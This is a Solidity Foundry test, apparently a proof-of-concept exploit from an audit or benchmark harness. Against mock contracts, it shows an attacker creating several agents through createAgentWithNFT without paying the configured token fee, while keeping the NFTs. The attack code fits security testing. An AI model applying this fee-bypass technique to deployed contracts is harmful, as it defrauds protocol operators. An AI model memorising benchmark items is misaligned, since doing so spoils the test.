// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L04b1b2_r3 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xA77AC4);
    uint256 constant K = 3;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        for (uint256 i = 1; i <= K; i++) {
            nft.mint(attacker, i);
        }
    }

    function _attack() private {
        vm.startPrank(attacker);
        for (uint256 i = 1; i <= K; i++) {
            bytes32 pid = keccak256(abi.encodePacked("project", i));
            blueprint.createAgentWithNFT(pid, "proposal", address(0), "server", i);
        }
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        _attack();

        // Attacker created K agents without paying the configured 100e18 fee
        assertEq(blueprint.totalDeploymentRequest(), K);
        assertEq(mockToken.balanceOf(attacker), 0);
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 0);
        // NFTs remain in attacker's wallet (not escrowed)
        assertEq(nft.ownerOf(1), attacker);
        assertEq(nft.ownerOf(K), attacker);
    }
}
